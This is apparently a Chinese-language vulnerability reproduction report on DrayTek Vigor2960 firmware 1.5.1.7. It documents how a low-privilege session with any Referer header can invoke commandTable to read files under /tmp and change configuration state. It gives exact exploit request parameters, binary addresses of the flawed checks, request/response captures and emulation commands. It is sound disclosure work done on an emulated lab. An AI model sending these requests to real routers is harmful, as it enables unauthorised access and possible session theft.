# VULN-cmdtbl-lowpriv-direct —— DrayTek Vigor2960 1.5.1.7 level-1（user）会话可直接调用 `commandTable` 读 `/tmp` 任意文件并改状态（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=commandTable`（handler vaddr 0x2dda0）
- 触发机理：
  - 0x2dda4 `getenv("HTTP_REFERER")`：仅检查**存在性**（为 NULL 返回 `status -17`），任意非空值都通过
  - 0x2ddb8 `bl 0x1e0d4`；0x2ddbc `cmp r0,#0; bgt` → 会话门是 **level > 0**，level-1（`user`）会话直接通过
  - `command` 经 0xbd78 数字校验 → atoi → 1..0x69 选中 0x46ad4 命令表中的一条；`parameter` 长度 1..0x7e，不能以 `-` 开头，经 0xbb94 白名单（字母数字 + `. - _ : ^ % @ +`，`*` 仅 command 16）
  - 对"原始参数"组（含 command 15 = `cat /tmp/`）参数与命令串**无空格拼接**；0x2e2e0 `system(buf)`，子进程 stdout 直接作为 HTTP 响应正文
  - 因此 level-1 会话 + 任意 Referer 就能 `command=15&parameter=<文件名>` 读 `/tmp/<文件名>`，`command=86` 还能改状态（写 uci delta `/tmp/.uci/ucarp_mode`）
- 可观察现象（level-1 会话）：
  - 认证：login `rv4user`（主组 `user`，gid 502）→ 正文 `user`，`/fw/tmp/session.json` 里 `level` = **1**
  - 对照（无会话，带 Referer）：`commandTable&command=15&parameter=<f>` → HTTP 200 `{"response": {"status": -10, ...}}`
  - 对照（无 Referer，带会话）：同请求 → HTTP 200 `{"response": {"status": -17, ...}}`
  - 对照（权限门）：同 level-1 会话发 `set_table` → `status 1`
  - 触发 1：`command=15&parameter=<f>` + Referer + level-1 会话 → HTTP 200 正文 = `/tmp/<f>` 内容（本次 nonce）
  - 触发 2：`command=86` + Referer + level-1 会话 → HTTP 200 空正文，容器内 `/tmp/.uci/ucarp_mode` = `ucarp_mode.general.manual_status=enable`
- 证据（本目录）：
  - `evidence/VULN-cmdtbl-lowpriv-direct.pcap` —— 109 帧真实 dumpcap 抓包（sha256 `9ff3c329bbf722ab2298785f4def6d8991586e96f2de78827cffc00449b5e1ad`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-cmdtbl-lowpriv-direct.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 需要**一个 level-1（主组 `user`，gid 502）本地账号**；出厂快照只有 `admin`（gid 500），PoC 用 `docker exec` 对 `/fw/etc/persistence/data/passwd` 追加/替换 `rv4user`（uid 601、gid 502，口令哈希 `openssl passwd -1` 现算）——等价于管理员创建的 appuser/sysuser 账号
- 需要任意非空 `Referer` 头（仅存在性检查，无值校验、无 token）
- 为让证据绑定本次运行，PoC 用 `docker exec` 在容器内 `/fw/tmp/<file>` 写一个只含本次 `REPRO_NONCE` 的文件，再用 `command=15` 读回；`command=86` 前先删除 `/fw/tmp/.uci/ucarp_mode` 以观察创建
- 未读取 `/tmp/session.json`（其中是活动会话 key）；按 hunt 的保密处理，**没有**把会话 key 写进证据
- 明确规定不覆盖：真机；其它 103 条命令（命令表 0x46ad4 中的 105 条只用到了 15 与 86）；`/tmp` 之外的文件（`parameter` 白名单不含 `/`）

## 3. 复现环境

- 固件：`Vigor2960 1.5.1.7`（revision 8229）UBIFS rootfs 解包到镜像 `/fw`；ARM 32-bit EABI4 LSB（glibc 2.7）
- 容器内 `qemu-arm-static` + `chroot /fw` 跑原厂 lighttpd（mod_cgi 调 `mainfunction.cgi`）；`/etc/passwd` → `/etc/persistence/data/passwd`；会话表 `/var/session.json`（`/var` → `/tmp`，即 `/fw/tmp/session.json`）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 <镜像 1.5.1.7>`（**本次验证实例**：容器 `vigor2960-rv4`、端口 `18124`、filter `tcp port 18124`）；验证完 `docker rm -f`

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
timeout 90 bash -c 'until curl -s --noproxy "*" -o /dev/null -w "%{http_code}" \
  http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done'
cd "$PROJ"
VIGOR_CONTAINER=vigor2960-1517 bash "$KIT/scripts/repro-verify.sh" \
  poc/vuln-cmdtbl-lowpriv-direct.py --target http://127.0.0.1:18096 \
  --cve VULN-cmdtbl-lowpriv-direct --project "$PROJ" \
  --capture-port 18096 --update-manifest --timeout 180
docker rm -f vigor2960-1517
```

PoC 单独试跑：`REPRO_NONCE=RV-xxx VIGOR_CONTAINER=vigor2960-1517 python3 poc/vuln-cmdtbl-lowpriv-direct.py --target http://127.0.0.1:18096`（PoC 自己建账号与 marker 文件，幂等）。

本次生成该 PCAP 的实例：容器 `vigor2960-rv4`、端口 `18124`、filter `tcp port 18124`（`evidence/MAP.tsv` 可查）。PoC 每次运行用 nonce 派生 marker 文件名，可重复执行。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-cmdtbl-lowpriv-direct.pcap`，109 帧，sha256 `9ff3c329bbf722ab2298785f4def6d8991586e96f2de78827cffc00449b5e1ad`
- 本次运行 nonce：`RV-b1aa297b13d92ab48bf53180`（见 `MANIFEST.json`；PCAP 原始字节可检索），`verified_at` `2026-12-22T04:16:10Z`
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18124`，started_at=`2026-12-22T04:09:33Z`，stopped_at=`2026-12-22T04:09:38Z`，tag=`rv-VULN-cmdtbl-lowpriv-direct-1797912573-2509211`
- 逐流摘要（共 7 个 POST / 7 个响应；全部请求带 `X-Repro-Nonce` 头）：

| 帧 | 请求（POST `/cgi-bin/mainfunction.cgi`）+ 头 | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=get_validation_code` | 12 | 200 `disable` |
| 20 | `action=login`（base64 用户名 `rv4user` / 口令） | 26 | 200 `user` + `Set-Cookie: SESSION_ID_VIGOR` |
| 36 | `action=commandTable&command=15&parameter=rv4ct_RVb1aa297b.txt`，有 `Referer`、**无**会话（对照） | 42 | 200 `status -10` |
| 52 | 同请求，**有会话、无 `Referer`**（对照） | 58 | 200 `status -17` |
| 68 | `action=set_table`（level-1 会话，权限门对照） | 74 | 200 `status 1` |
| 85 | `action=commandTable&command=15&parameter=rv4ct_RVb1aa297b.txt`，有 `Referer` + level-1 会话（**触发 1**） | 91 | 200 正文 `RV-b1aa297b13d92ab48bf53180\n`（28 字节） |
| 101 | `action=commandTable&command=86`，有 `Referer` + level-1 会话（**触发 2**） | 105 | 200 空正文 |

### 5.2 关键响应 / 容器观测

- `session.json`：`rv4user` 的 session `level=1`（PoC 只打印 level，不打印 key）
- 帧 85→91 正文 = 容器内 `/fw/tmp/rv4ct_RVb1aa297b.txt` 内容 = 本次 `REPRO_NONCE`（`RV-b1aa297b13d92ab48bf53180`）
- 帧 101→105 后：`docker exec <容器> cat /fw/tmp/.uci/ucarp_mode` = `ucarp_mode.general.manual_status=enable`（请求前该文件不存在）
- 帧 36→42（无 Cookie）`status -10`；帧 52→58（无 Referer）`status -17`；帧 68→74（同会话 set_table）`status 1`
- 每次请求都带 `X-Repro-Nonce: RV-b1aa297b13d92ab48bf53180`

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 账号 | `rv4user` gid 502 | passwd 中 1 条 | 1 条 |
| 认证 | login `rv4user` | 正文 `user`，session level=1 | 200 `user`，level 1 |
| 对照 | commandTable 无 Cookie（有 Referer） | `status -10` | 200 `status -10` |
| 对照 | commandTable 有会话无 Referer | `status -17` | 200 `status -17` |
| 对照（门限） | level-1 会话发 set_table | `status 1` | 200 `status 1` |
| 触发 1 | `command=15&parameter=<f>` + Referer + 会话 | 正文=文件内容（nonce） | 200，`RV-b1aa297b13d92ab48bf53180\n` |
| 触发 2 | `command=86` + Referer + 会话 | `/tmp/.uci/ucarp_mode` 被写入 | 文件内容 `ucarp_mode.general.manual_status=enable` |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真（`chroot /fw`，仅 vendor lighttpd + mainfunction.cgi）验证，未上真机；未验证 WAN 侧暴露
- level-1 账号是 PoC 通过 `docker exec` 写入本地 passwd 的模拟（出厂无 low-priv 账号）；真机上需管理员先建号
- 只用了命令 15（`cat /tmp/`）与 86；命令表里其余 103 条（重启服务、cfg_local 删除/恢复、portal log 删除等）未逐一动态测试
- **未读取** `/tmp/session.json`（含活动会话 key，属敏感数据）："低权限可读会话表进而接管管理员会话" 属静态推断（`/var` → `/tmp` 与 0x1c4f4 路径），本次只用自建文件证明了 `/tmp` 任意文件读
- `parameter` 白名单不含 `/`，因此只能读 `/tmp/` 下文件，未能越出目录（这个边界如实记录）
- PCAP 里可见本 PoC 自建 lab 账号 `rv4user` 的 base64 用户名与口令，以及会话 Cookie（仅本地仿真测试凭据；报告不写 Cookie 值）
- hunt 阶段证据在 `../draytek_vigor2960_1.5.1.7_hunt11/hunt/findings/VULN-cmdtbl-lowpriv-direct.md`，与本复现交付互相独立

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` `commandTable` 0x2dda0（0x2dda4 `getenv("HTTP_REFERER")`、门 0x2ddb8/0x2ddbc、0xbd78 数字校验、命令表 0x46ad4、`parameter` 白名单 0xbb94、`system` 0xa470）；门 0x1e0d4；`/fw/var` → `/tmp`
- 关联：`VULN-certcontent-lowpriv`（同轮另一 level > 0 门）、`VULN-modifyrow-lowpriv`、`VULN-operator-l4-settable-eval`
- CWE-269: Improper Privilege Management / CWE-284
